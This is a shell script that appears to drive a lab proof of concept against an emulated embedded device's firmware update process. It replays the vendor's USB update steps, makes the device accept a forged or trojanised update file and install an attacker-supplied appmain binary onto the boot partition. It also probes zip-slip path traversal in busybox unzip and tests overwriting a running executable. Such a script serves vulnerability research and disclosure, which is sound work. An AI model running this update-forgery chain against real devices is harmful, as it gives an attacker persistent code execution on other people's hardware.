#!/bin/sh
# Lab driver executed from the serial shell of the emulated Mini-4S guest (vendor busybox ash),
# after the firmware's own /init -> /etc/inittab -> /etc/init.d/rcS chain has run.
export PATH=/sbin:/bin:/usr/sbin:/usr/bin TERM=dumb
run() { LD_PRELOAD=/lab/hook.so "$@"; }        # lab_hook.so: calls vendor update code, exits before main()
echo __POC_BEGIN__
echo "== [A] guest + boot-partition stand-in /mnt (files exactly as an installed update leaves them)"
uname -m
ls -l /mnt /mnt/usr /media | grep -vE ' (data|etc|jffs2|temp|yaffs)$'
sha256sum /mnt/F9_sw_D19.bin /mnt/appmain /mnt/image.bin | cut -c1-64,65-
echo "== [B] CONTROL: genuine appmain parses the GENUINE update file (CreateUpdateFile only)"
run /lab/appmain.genuine </dev/null; echo "[lab] exit=$?"
ls -l /tmp
echo "== [C] the command btnConfirm_Click runs for the USB stick (0x71df8): unzip -o /media/Update.zip -d /mnt/"
unzip -o /media/Update.zip -d /mnt/; echo "[lab] unzip exit=$?"
sha256sum /mnt/F9_sw_D19.bin | cut -c1-64,65-
cp /mnt/F9_sw_D19.bin /lab/forged_full.bin
rm -f /tmp/*
echo "== [D] POC variant A: genuine appmain parses the TAMPERED update file (every section changed, versions 9.999)"
run /lab/appmain.genuine </dev/null; echo "[lab] exit=$?"
ls -l /tmp
sha256sum /tmp/boot.bin /tmp/image.bin /tmp/f9chip.bin /tmp/linuxcom /tmp/appmain /tmp/Default.par | cut -c1-64,65-
rm -f /tmp/*
cp /lab/F9_sw_D19.appmain_only.bin /mnt/F9_sw_D19.bin
echo "== [D2] POC variant B: only the appmain payload is trojanised, header + all version strings are the vendor's"
head -c 56 /mnt/F9_sw_D19.bin | od -An -c | tr -s ' ' | tr -d '\n'; echo
run /lab/appmain.genuine </dev/null; echo "[lab] exit=$?"
ls -l /tmp
sha256sum /tmp/appmain | cut -c1-64,65-
rm -f /tmp/*
cp /lab/forged_full.bin /mnt/F9_sw_D19.bin
echo "== [E] POC: copy stage with the vendor CopyFile()/msystem() (the calls of btnConfirm_Click 0x72164-0x72390)"
run /lab/appmain.genuine install </dev/null >/tmp/install.log 2>&1; echo "[lab] exit=$?"
grep -vE '^ *(inflating|creating|extracting): ' /tmp/install.log
echo "[lab] $(grep -cE '^ *inflating: ' /tmp/install.log) 'inflating:' lines of 'unzip -o /mnt/res.zip -d /mnt' elided"
ls -l /mnt /mnt/usr | grep -vE ' (data|etc|jffs2|temp|yaffs|font|bitmap)$'
sha256sum /mnt/boot.bin /mnt/image.bin /mnt/f9chip.bin /mnt/linuxcom /mnt/appmain /mnt/usr/Default.par /mnt/usbkey /mnt/mplayer | cut -c1-64,65-
echo "== [F] POC: the appmain now on the boot partition is the attacker's file (rcS runs ./appmain from /mnt)"
run /mnt/appmain </dev/null; echo "[lab] exit=$?"
echo "== [G] extra probe: busybox unzip path handling for the unauthenticated 'unzip -o <usb> -d /mnt/'"
unzip -o /lab/slip.zip -d /mnt/; echo "[lab] unzip exit=$?"
ls -l /lab/ZIPSLIP_PROBE /mnt/ZIPSLIP_PROBE /mnt/lab/ZIPSLIP_PROBE /ZIPSLIP_PROBE 2>&1
echo "== [H] note: vendor busybox 'cp -f' over a running executable (appmain replaces /mnt/appmain while running)"
cp /bin/busybox /tmp/zz; ln -sf /tmp/zz /tmp/busybox; /tmp/busybox sleep 20 & sleep 1
ls -l /proc/$!/exe
cp -f /bin/busybox /tmp/zz; echo "[lab] cp exit=$?"
kill $! 2>/dev/null
echo __POC_END__
